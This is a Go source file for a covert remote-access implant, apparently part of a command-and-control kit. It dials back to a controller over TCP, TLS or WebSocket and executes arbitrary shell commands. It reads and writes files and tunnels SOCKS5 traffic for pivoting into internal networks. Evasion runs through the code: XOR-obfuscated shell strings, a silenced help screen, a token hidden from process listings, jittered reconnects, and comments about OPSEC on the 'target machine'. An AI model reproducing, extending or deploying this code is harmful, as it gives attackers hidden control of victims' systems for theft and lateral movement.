// 静态二进制：反连控制端，等待指令执行。
package main

import (
	"bufio"
	"io"

	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"flag"
	"fmt"
	"github.com/hashicorp/yamux"
	"math/rand"
	"net"
	"os"
	"os/exec"
	"os/user"
	"path/filepath"
	"runtime"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	"coreutil/internal/link"
	"coreutil/internal/proto"
	"coreutil/internal/relay"
	"coreutil/internal/tlsx"
	"coreutil/internal/ws"
	"crypto/tls"
)

var (
	serverAddr = flag.String("c", "", "")
	token      = flag.String("t", "", "")
	tokenFile  = flag.String("tf", "", "静态 token 文件（trim 后使用，优先于 -t）")
	agentID    = flag.String("i", "", "")
	reconnect  = flag.Int("r", 10, "")
	proxyAddr  = flag.String("proxy", "", "")
	quiet      = flag.Bool("q", false, "")
	tlsEnable  = flag.Bool("tls", false, "")
	tlsPin     = flag.String("pin", "", "")
)

// obf: 关键串异或混淆（key 循环），运行时解密 — 避免明文特征落盘
var _obfKey = []byte{0x9e, 0x3c, 0x71, 0xb5, 0x4a}

func dec(b []byte) string {
	out := make([]byte, len(b))
	for i, c := range b {
		out[i] = c ^ _obfKey[i%len(_obfKey)]
	}
	return string(out)
}

var (
	_obfSH     = []byte{0xb1, 0x5e, 0x18, 0xdb, 0x65, 0xed, 0x54}
	_obfSHDash = []byte{0xb3, 0x5f}
	_obfUnk    = []byte{0xeb, 0x52, 0x1a, 0xdb, 0x25, 0xe9, 0x52, 0x51, 0xc1, 0x2b, 0xed, 0x57, 0x4b, 0x95}
	_obfSocks  = []byte{0xed, 0x53, 0x12, 0xde, 0x39, 0xab, 0x06, 0x5e, 0x9a}
)

func logf(format string, a ...any) {
	if *quiet {
		return
	}
	fmt.Fprintf(os.Stderr, format+"\n", a...)
}

// ---- socks5 客户端（RFC 1928 CONNECT，手写保持零依赖）----

func socks5Dial(proxy, target string) (net.Conn, error) {
	p := strings.TrimPrefix(proxy, dec(_obfSocks))
	conn, err := net.DialTimeout("tcp", p, 10*time.Second)
	if err != nil {
		return nil, fmt.Errorf("socks dial %s: %w", p, err)
	}
	// 问候: 版本5, 1 方法(无认证)
	if _, err := conn.Write([]byte{0x05, 0x01, 0x00}); err != nil {
		conn.Close()
		return nil, err
	}
	var resp [2]byte
	if _, err := conn.Read(resp[:]); err != nil || resp[0] != 0x05 || resp[1] != 0x00 {
		conn.Close()
		return nil, fmt.Errorf("socks handshake failed")
	}
	// CONNECT 请求: 目标 host:port
	host, portStr, err := net.SplitHostPort(target)
	if err != nil {
		conn.Close()
		return nil, err
	}
	port, err := strconv.Atoi(portStr)
	if err != nil {
		conn.Close()
		return nil, err
	}
	req := []byte{0x05, 0x01, 0x00}
	if ip := net.ParseIP(host); ip != nil {
		if v4 := ip.To4(); v4 != nil {
			req = append(req, 0x01)
			req = append(req, v4...)
		} else {
			req = append(req, 0x04)
			req = append(req, ip.To16()...)
		}
	} else {
		req = append(req, 0x03, byte(len(host)))
		req = append(req, []byte(host)...)
	}
	req = append(req, byte(port>>8), byte(port&0xff))
	if _, err := conn.Write(req); err != nil {
		conn.Close()
		return nil, err
	}
	// 读 CONNECT 响应: VER REP RSV ATYP ... 至少 4 字节，REP=0 成功
	var hdr [4]byte
	if _, err := conn.Read(hdr[:]); err != nil {
		conn.Close()
		return nil, err
	}
	if hdr[0] != 0x05 || hdr[1] != 0x00 {
		conn.Close()
		return nil, fmt.Errorf("socks connect failed: rep=%d", hdr[1])
	}
	// 跳过 BND.ADDR/BND.PORT
	skip := 0
	switch hdr[3] {
	case 0x01:
		skip = 4
	case 0x03:
		var l [1]byte
		if _, err := conn.Read(l[:]); err != nil {
			conn.Close()
			return nil, err
		}
		skip = int(l[0])
	case 0x04:
		skip = 16
	}
	buf := make([]byte, skip+2)
	if _, err := conn.Read(buf); err != nil {
		conn.Close()
		return nil, err
	}
	return conn, nil
}

// ---- 工具 ----

func genID() string {
	h, _ := os.Hostname()
	return fmt.Sprintf("%s-%d", h, os.Getpid())
}

func whoami() string {
	if u, err := user.Current(); err == nil {
		return u.Username
	}
	return "?"
}

// ---- Phase B: 后台任务原语 ----

// ringBuffer 固定容量环形字节缓冲：写满覆盖最旧，tail(n) 返回最近 n 字节。
// 解决 strings.Builder 全量缓冲吃内存 + proto 64MB 上限截断的问题。
type ringBuffer struct {
	mu  sync.Mutex
	buf []byte
	cap int
}

func newRingBuffer(capBytes int) *ringBuffer {
	return &ringBuffer{cap: capBytes}
}

func (r *ringBuffer) Write(p []byte) (int, error) {
	r.mu.Lock()
	defer r.mu.Unlock()
	r.buf = append(r.buf, p...)
	if len(r.buf) > r.cap {
		// 超容：拷到定长切片，防止 backing array 无限增长
		tmp := make([]byte, r.cap)
		copy(tmp, r.buf[len(r.buf)-r.cap:])
		r.buf = tmp
	}
	return len(p), nil
}

func (r *ringBuffer) tail(n int) string {
	r.mu.Lock()
	defer r.mu.Unlock()
	if n <= 0 || n > len(r.buf) {
		n = len(r.buf)
	}
	return string(r.buf[len(r.buf)-n:])
}

// bgTask 一个后台运行的 exec 任务的状态。
type bgTask struct {
	id        string
	cmd       *exec.Cmd
	startedAt time.Time
	mu        sync.Mutex
	stdout    *ringBuffer
	stderr    *ringBuffer
	exitCode  int
	err       string
	finished  bool
}

var (
	bgReg   = map[string]*bgTask{}
	bgRegMu sync.RWMutex
)

func genBgID() string {
	return fmt.Sprintf("bg-%d-%04d", time.Now().UnixNano(), rand.Intn(10000))
}

func lookupBg(id string) *bgTask {
	bgRegMu.RLock()
	defer bgRegMu.RUnlock()
	return bgReg[id]
}

func runTask(t *proto.Msg, hub *link.Hub) *proto.Msg {
	res := &proto.Msg{Type: proto.MsgResult, TaskID: t.TaskID, Task: t.Task, OK: false}
	switch t.Task {
	case proto.TaskExec:
		bin, args := shellCmd(t.Cmd)
		cmd := exec.Command(bin, args...)
		var so, se strings.Builder
		cmd.Stdout = &so
		cmd.Stderr = &se
		cmd.Env = os.Environ()
		err := cmd.Run()
		res.Stdout = so.String()
		res.Stderr = se.String()
		if err != nil {
			if ee, ok := err.(*exec.ExitError); ok {
				res.ExitCode = ee.ExitCode()
				res.OK = true
			} else {
				res.Err = err.Error()
				return res
			}
		} else {
			res.OK = true
		}
	case proto.TaskRead:
		b, err := os.ReadFile(t.Path)
		if err != nil {
			res.Err = err.Error()
			return res
		}
		res.Data = base64.StdEncoding.EncodeToString(b)
		res.OK = true
	case proto.TaskWrite:
		b, err := base64.StdEncoding.DecodeString(t.Data)
		if err != nil {
			res.Err = err.Error()
			return res
		}
		flags := os.O_CREATE | os.O_WRONLY
		if t.Append {
			flags |= os.O_APPEND
		} else {
			flags |= os.O_TRUNC
		}
		f, err := os.OpenFile(t.Path, flags, 0o644)
		if err != nil {
			res.Err = err.Error()
			return res
		}
		defer f.Close()
		if _, err := f.Write(b); err != nil {
			res.Err = err.Error()
			return res
		}
		res.OK = true
	case proto.TaskList:
		ents, err := os.ReadDir(t.Path)
		if err != nil {
			res.Err = err.Error()
			return res
		}
		var names []string
		for _, e := range ents {
			name := e.Name()
			if e.IsDir() {
				name += "/"
			}
			names = append(names, name)
		}
		sort.Strings(names)
		res.Entries = names
		res.OK = true
	case proto.TaskInfo:
		res.Stdout = fmt.Sprintf("os=%s arch=%s host=%s user=%s pid=%d cwd=%s",
			runtime.GOOS, runtime.GOARCH, host(), whoami(), os.Getpid(), cwd())
		res.OK = true
	case proto.TaskUpload:
		return runTask(&proto.Msg{Type: proto.MsgTask, TaskID: t.TaskID, Task: proto.TaskWrite, Path: t.Path, Data: t.Data}, hub)
	case proto.TaskDownload:
		return runTask(&proto.Msg{Type: proto.MsgTask, TaskID: t.TaskID, Task: proto.TaskRead, Path: t.Path}, hub)
	case proto.TaskKill:
		res.OK = true
		res.Stdout = "bye"
		go func() {
			time.Sleep(300 * time.Millisecond)
			os.Exit(0)
		}()
	case proto.TaskExecBg:
		// 后台执行：派发即返回 bg id，exec 在 goroutine 里跑，输出进 ringBuffer。
		// 不占 server dispatch 等待槽（result 立即返回），不阻塞 agent 消息循环。
		bin, args := shellCmd(t.Cmd)
		cmd := exec.Command(bin, args...)
		bt := &bgTask{
			id:        genBgID(),
			cmd:       cmd,
			startedAt: time.Now(),
			stdout:    newRingBuffer(256 * 1024), // 256KB stdout 封顶
			stderr:    newRingBuffer(64 * 1024),  // 64KB stderr 封顶
		}
		cmd.Stdout = bt.stdout
		cmd.Stderr = bt.stderr
		cmd.Env = os.Environ()
		if err := cmd.Start(); err != nil {
			res.Err = err.Error()
			return res
		}
		bgRegMu.Lock()
		bgReg[bt.id] = bt
		bgRegMu.Unlock()
		res.OK = true
		res.BgID = bt.id
		res.Stdout = bt.id
		go func() {
			err := cmd.Wait()
			bt.mu.Lock()
			bt.finished = true
			if err != nil {
				if ee, ok := err.(*exec.ExitError); ok {
					bt.exitCode = ee.ExitCode()
				} else {
					bt.err = err.Error()
				}
			}
			bt.mu.Unlock()
		}()
	case proto.TaskStatus:
		bt := lookupBg(t.BgID)
		if bt == nil {
			res.Err = "no such bg task: " + t.BgID
			return res
		}
		bt.mu.Lock()
		state := "running"
		if bt.finished {
			state = "done"
			if bt.exitCode != 0 || bt.err != "" {
				state = "failed"
			}
		}
		res.OK = true
		res.ExitCode = bt.exitCode
		n := 4096
		if t.Limit > 0 {
			n = t.Limit
		}
		res.Stdout = fmt.Sprintf("state=%s exit=%d started=%s err=%s\n--- stdout tail ---\n%s\n--- stderr tail ---\n%s",
			state, bt.exitCode, bt.startedAt.Format(time.RFC3339), bt.err,
			bt.stdout.tail(n), bt.stderr.tail(n/2))
		bt.mu.Unlock()
	case proto.TaskLogTail:
		bt := lookupBg(t.BgID)
		if bt == nil {
			res.Err = "no such bg task: " + t.BgID
			return res
		}
		n := 4096
		if t.Limit > 0 {
			n = t.Limit
		}
		res.OK = true
		res.Stdout = bt.stdout.tail(n)
		res.Stderr = bt.stderr.tail(n / 2)
	case proto.TaskCancel:
		bt := lookupBg(t.BgID)
		if bt == nil {
			res.Err = "no such bg task: " + t.BgID
			return res
		}
		if bt.cmd.Process == nil {
			res.Err = "process not started"
			return res
		}
		err := bt.cmd.Process.Kill()
		if err != nil {
			res.Err = err.Error()
			return res
		}
		// 立即标记为失败/已杀，不等 goroutine 的 Wait() 返回（避免 status 竞态显示 running）
		bt.mu.Lock()
		bt.finished = true
		bt.exitCode = -1
		bt.mu.Unlock()
		res.OK = true
		res.Stdout = "killed " + t.BgID
	case proto.TaskSocksExpose:
		if t.MuxOp == "close" {
			if err := closeSocksExpose(t.Cmd); err != nil {
				res.Err = err.Error()
				return res
			}
			res.OK = true
			res.Stdout = "socks expose closed: " + t.Cmd
			return res
		}
		if err := serveSocksExpose(t.Cmd); err != nil {
			res.Err = err.Error()
			return res
		}
		res.OK = true
		res.Stdout = "socks exposed on " + t.Cmd
	case proto.TaskSocks:
		if err := serveSocksOn(hub, t.MuxID); err != nil {
			res.Err = err.Error()
			return res
		}
		res.OK = true
		res.Stdout = fmt.Sprintf("socks serving on mux %d", t.MuxID)
	default:
		res.Err = dec(_obfUnk) + string(t.Task)
	}
	return res
}

func host() string {
	h, _ := os.Hostname()
	return h
}
func cwd() string {
	c, _ := os.Getwd()
	return c
}
func shell() string {
	if runtime.GOOS == "windows" {
		return "cmd"
	}
	return dec(_obfSH)
}
func shellArg() string {
	if runtime.GOOS == "windows" {
		return "/c"
	}
	return dec(_obfSHDash)
}

// ensureBusyBox Windows 释出内嵌 busybox 到临时目录（供 sh 语法执行），失败返回空
var _bbPathOnce sync.Once
var _bbPath string

func ensureBusyBox() string {
	if runtime.GOOS != "windows" || len(busyBoxExe) == 0 {
		return ""
	}
	_bbPathOnce.Do(func() {
		dir := filepath.Join(os.TempDir(), "bb")
		p := filepath.Join(dir, "busybox.exe")
		if _, err := os.Stat(p); err == nil {
			_bbPath = p
			return
		}
		if err := os.MkdirAll(dir, 0o755); err != nil {
			return
		}
		if err := os.WriteFile(p, busyBoxExe, 0o755); err != nil {
			return
		}
		_bbPath = p
	})
	return _bbPath
}

// shellCmd 返回执行命令用的 (程序, 参数)：Windows 优先 busybox sh（Unix 语法 + 透传系统 exe），
// 不可用时回退 cmd /c；类 Unix 用 /bin/sh -c。
func shellCmd(raw string) (string, []string) {
	if runtime.GOOS == "windows" {
		if bb := ensureBusyBox(); bb != "" {
			return bb, []string{"sh", "-c", raw}
		}
		return "cmd", []string{"/c", raw}
	}
	return dec(_obfSH), []string{dec(_obfSHDash), raw}
}

// dial 按配置走 socks5 代理或直连
func dial() (net.Conn, error) {
	var conn net.Conn
	var err error
	if *proxyAddr != "" {
		conn, err = socks5Dial(*proxyAddr, *serverAddr)
	} else {
		conn, err = net.DialTimeout("tcp", *serverAddr, 10*time.Second)
	}
	if err != nil {
		return nil, err
	}
	if *tlsEnable {
		cfg, cerr := tlsx.ClientConfig(*tlsPin)
		if cerr != nil {
			conn.Close()
			return nil, cerr
		}
		tc := tls.Client(conn, cfg)
		if err := tc.Handshake(); err != nil {
			conn.Close()
			return nil, err
		}
		return tc, nil
	}
	return conn, nil
}

// msgLink 消息通道抽象：TCP/TLS 用长度前缀帧，WS 用 binary frame（payload=JSON）
type msgLink interface {
	Send(*proto.Msg) error
	Recv() (*proto.Msg, error)
	Close() error
}

type tcpLink struct {
	conn net.Conn
	r    *bufio.Reader
}

func (l *tcpLink) Send(m *proto.Msg) error { return proto.WriteMsg(l.conn, m) }
func (l *tcpLink) Recv() (*proto.Msg, error) {
	return proto.ReadMsg(l.r)
}
func (l *tcpLink) Close() error { return l.conn.Close() }

type wsLink struct {
	c *ws.Conn
}

func (l *wsLink) Send(m *proto.Msg) error {
	b, err := json.Marshal(m)
	if err != nil {
		return err
	}
	return l.c.WriteFrame(b, true)
}
func (l *wsLink) Recv() (*proto.Msg, error) {
	payload, err := l.c.ReadFrame()
	if err != nil {
		return nil, err
	}
	var m proto.Msg
	if err := json.Unmarshal(payload, &m); err != nil {
		return nil, err
	}
	return &m, nil
}
func (l *wsLink) Close() error { return l.c.Close() }

// dialLink 按 -c 前缀建立链路：ws:// / wss:// → WebSocket；否则 TCP（可 TLS）
func dialLink() (msgLink, error) {
	addr := *serverAddr
	if strings.HasPrefix(addr, "ws://") || strings.HasPrefix(addr, "wss://") {
		c, err := dialWS(addr)
		if err != nil {
			return nil, err
		}
		return &wsLink{c: c}, nil
	}
	conn, err := dialTCP(addr)
	if err != nil {
		return nil, err
	}
	return &tcpLink{conn: conn, r: bufio.NewReader(conn)}, nil
}

// dialWS 建立 ws/wss 链路，**与 -proxy 兼容**（先经 socks5 拨号，再按需 TLS，最后 ws 握手）。
//
// 2026-10-02 修：原实现直接调 ws.Dial ⇒ 内部 net.Dial/tls.Dial **完全绕过 -proxy**，
// 而 -proxy 是多层内网"串联出网"的唯一通路（实测：`-c ws://… -proxy socks5://…` 时
// 代理日志 0 条 CONNECT，agent 却直连上线 = 静默失效）。现在两条链路语义一致。
func dialWS(addr string) (*ws.Conn, error) {
	var tcfg *tls.Config
	if *tlsEnable {
		cfg, err := tlsx.ClientConfig(*tlsPin)
		if err != nil {
			return nil, err
		}
		tcfg = cfg
	}
	if *proxyAddr == "" {
		return ws.Dial(addr, tcfg, "/")
	}
	host, err := ws.HostPort(addr)
	if err != nil {
		return nil, err
	}
	conn, err := socks5Dial(*proxyAddr, host)
	if err != nil {
		return nil, err
	}
	if strings.HasPrefix(addr, "wss://") {
		if tcfg == nil {
			conn.Close()
			return nil, fmt.Errorf("wss via proxy requires -tls -pin")
		}
		tc := tls.Client(conn, tcfg)
		if err := tc.Handshake(); err != nil {
			conn.Close()
			return nil, err
		}
		conn = tc
	}
	return ws.DialConn(conn, addr, "/")
}

// dialTCP 原 dial：直连/socks5 + 可选 TLS
func dialTCP(addr string) (net.Conn, error) {
	var conn net.Conn
	var err error
	if *proxyAddr != "" {
		conn, err = socks5Dial(*proxyAddr, addr)
	} else {
		conn, err = net.DialTimeout("tcp", addr, 10*time.Second)
	}
	if err != nil {
		return nil, err
	}
	if *tlsEnable {
		cfg, cerr := tlsx.ClientConfig(*tlsPin)
		if cerr != nil {
			conn.Close()
			return nil, cerr
		}
		tc := tls.Client(conn, cfg)
		if err := tc.Handshake(); err != nil {
			conn.Close()
			return nil, err
		}
		return tc, nil
	}
	return conn, nil
}

// ---- 穿透（在 mux 通道上跑 SOCKS5 服务端）----
//
// 数据通路：控制侧本地监听 → yamux 流 → 本文件 |relay.Serve| → 目标（本机网络栈）。
// 要点：目标机上**不开监听端口**、**不新增连接**、**不新增第三方二进制**；
// 隧道流量复用已有控制连接（OPSEC 行为面零变化）。
var (
	socksMu   sync.Mutex
	socksSess = map[uint32]*yamux.Session{}
)

// agent 侧暴露的 SOCKS 监听（addr -> listener）
var (
	exposeMu  sync.Mutex
	exposeLns = map[string]net.Listener{}
)

func agentYamuxCfg() *yamux.Config {
	c := yamux.DefaultConfig()
	if *quiet {
		c.LogOutput = io.Discard
	}
	return c
}

// serveSocksExpose 在 agent 本机网络监听一个 SOCKS5 端口（供同网段无出网主机经它回连）。
// ⚠️ 与控制侧监听相反：这会**在目标机上开监听端口**（可被 `ss -tln` 看到），
// 只在"打穿下一层、且该跳对抗等级可接受"时使用；用完应停掉。
// closeSocksExpose 停掉一个 agent 侧暴露的 SOCKS 监听（收尾；别把端口留在目标机上）。
func closeSocksExpose(addr string) error {
	exposeMu.Lock()
	ln := exposeLns[addr]
	delete(exposeLns, addr)
	exposeMu.Unlock()
	if ln == nil {
		return fmt.Errorf("expose: no listener at %s", addr)
	}
	return ln.Close()
}

func serveSocksExpose(addr string) error {
	if addr == "" {
		return fmt.Errorf("expose: empty listen address")
	}
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		return err
	}
	exposeMu.Lock()
	if old := exposeLns[addr]; old != nil {
		_ = old.Close()
	}
	exposeLns[addr] = ln
	exposeMu.Unlock()
	logf("socks: exposed on %s (同网段主机可 -proxy socks5://<本机IP>:%d)", ln.Addr(), ln.Addr().(*net.TCPAddr).Port)
	go func() {
		defer func() {
			exposeMu.Lock()
			if exposeLns[addr] == ln {
				delete(exposeLns, addr)
			}
			exposeMu.Unlock()
			_ = ln.Close()
			logf("socks: expose %s closed", addr)
		}()
		for {
			c, err := ln.Accept()
			if err != nil {
				return
			}
			go func() {
				_ = relay.Serve(c, func(nw, a string) (net.Conn, error) {
					return net.DialTimeout(nw, a, 10*time.Second)
				}, logf)
			}()
		}
	}()
	return nil
}

// serveSocksOn 在 mux 通道 muxID 上开 yamux 服务端并逐流跑 SOCKS5。
func serveSocksOn(hub *link.Hub, muxID uint32) error {
	c := hub.Get(muxID)
	if c == nil {
		return fmt.Errorf("mux channel %d not open", muxID)
	}
	sess, err := yamux.Server(c, agentYamuxCfg())
	if err != nil {
		return err
	}
	socksMu.Lock()
	if old := socksSess[muxID]; old != nil {
		_ = old.Close()
	}
	socksSess[muxID] = sess
	socksMu.Unlock()
	logf("socks: serving on mux channel %d", muxID)
	go func() {
		defer func() {
			socksMu.Lock()
			if socksSess[muxID] == sess {
				delete(socksSess, muxID)
			}
			socksMu.Unlock()
			_ = sess.Close()
			logf("socks: mux channel %d closed", muxID)
		}()
		for {
			st, err := sess.AcceptStream()
			if err != nil {
				return
			}
			go func() {
				// 域名原样交给本地解析（socks5h 语义在 relay 侧保证）
				_ = relay.Serve(st, func(nw, addr string) (net.Conn, error) {
					return net.DialTimeout(nw, addr, 10*time.Second)
				}, logf)
			}()
		}
	}()
	return nil
}

// handleConn 处理一次连接生命周期
func handleConn(ln msgLink) {
	defer ln.Close()
	// Phase A: 异步执行任务。runTask 在 goroutine 里跑，主循环立即继续 Recv，
	// 长 exec 不再阻塞 rtx_read / 其它 rtx_exec（agent 单线程消息循环的根因）。
	// server 端 dispatch 按 TaskID 路由 result（pending sync.Map），天然支持乱序回传，
	// 故 agent 侧乱序 Send result 会被正确投递到对应等待 channel。
	// 并发 Send 必须加锁：4 字节长度前缀帧交错会损坏协议帧。
	var sendMu sync.Mutex
	send := func(m *proto.Msg) error {
		sendMu.Lock()
		defer sendMu.Unlock()
		return ln.Send(m)
	}
	hub := link.NewHub(send)
	hello := &proto.Msg{
		Type:     proto.MsgHello,
		AgentID:  *agentID,
		Token:    *token,
		Hostname: host(),
		OS:       runtime.GOOS,
		Arch:     runtime.GOARCH,
		User:     whoami(),
		PID:      os.Getpid(),
	}
	if err := send(hello); err != nil {
		return
	}
	for {
		m, err := ln.Recv()
		if err != nil {
			return
		}
		if hub.Handle(m) {
			continue // mux 流式承载：已由 link.Hub 消费，非控制消息
		}
		switch m.Type {
		case proto.MsgTask:
			go func(m *proto.Msg) {
				res := runTask(m, hub)
				_ = send(res) // 发送失败只忽略；主循环 Recv 会感知断连并退出
			}(m)
		case proto.MsgPing:
			_ = send(&proto.Msg{Type: proto.MsgBeat, AgentID: *agentID})
		}
	}
}

func main() {
	flag.Parse()
	// 静态 token 解析顺序：-tf 文件 > -t 参数 > RTX_TOKEN 环境变量。
	// 全部固定不变，不做动态生成/协商——避免 server 重启导致 token 漂移。
	if *tokenFile != "" {
		b, err := os.ReadFile(*tokenFile)
		if err != nil {
			os.Exit(1)
		}
		*token = strings.TrimSpace(string(b))
	}
	// token 可走环境变量：避免出现在目标机的进程 cmdline 里（ps/proc 可见）
	if *token == "" {
		*token = os.Getenv("RTX_TOKEN")
	}
	flag.Usage = func() {} // 静默帮助
	if *serverAddr == "" || *token == "" {
		os.Exit(1)
	}
	if *tlsEnable && *tlsPin == "" {
		os.Exit(1) // TLS 需 -pin <server 证书指纹>
	}
	// 明文门禁（2026-10-02）：-proxy 是"串联出网"的通路，链路上每一跳中转机都会
	// 看到明文控制流量与文件内容 ⇒ 必须真加密。三种配置分别判定：
	//   host:port   + -tls -pin  → 加密 ✓
	//   wss://...   + -tls -pin  → 加密 ✓
	//   ws://...    + -tls       → ⛔ ws 分支不使用 -tls（明文），必须改用 wss://
	if *proxyAddr != "" && !(*tlsEnable && *tlsPin != "" && !strings.HasPrefix(*serverAddr, "ws://")) {
		fmt.Fprintln(os.Stderr, "[!] 拒绝启动：-proxy 必须与 -tls -pin 同用，且不可用 ws://（明文）")
		fmt.Fprintln(os.Stderr, "      理由：串联链路的中转跳板能看到全部明文流量；ws:// 不使用 -tls，请改用 wss://")
		os.Exit(1)
	}
	if *agentID == "" {
		*agentID = genID()
	}
	via := ""
	if *proxyAddr != "" {
		via = " via " + *proxyAddr
	}
	logf("id=%s -> %s%s", *agentID, *serverAddr, via)
	for {
		link, err := dialLink()
		if err != nil {
			s := sleepWithJitter(*reconnect)
			logf("dial fail: %v (retry %ds)", err, s)
			time.Sleep(time.Duration(s) * time.Second)
			continue
		}
		logf("up")
		handleConn(link)
		s := sleepWithJitter(*reconnect)
		logf("down, retry %ds", s)
		time.Sleep(time.Duration(s) * time.Second)
	}
}

// sleepWithJitter 返回 base 的 0.5-1.5 倍随机值
func sleepWithJitter(base int) int {
	if base <= 0 {
		return 10
	}
	return base/2 + rand.Intn(base+1)
}

// 占位防 unused import（binary 保留给未来扩展）
var _ = binary.BigEndian
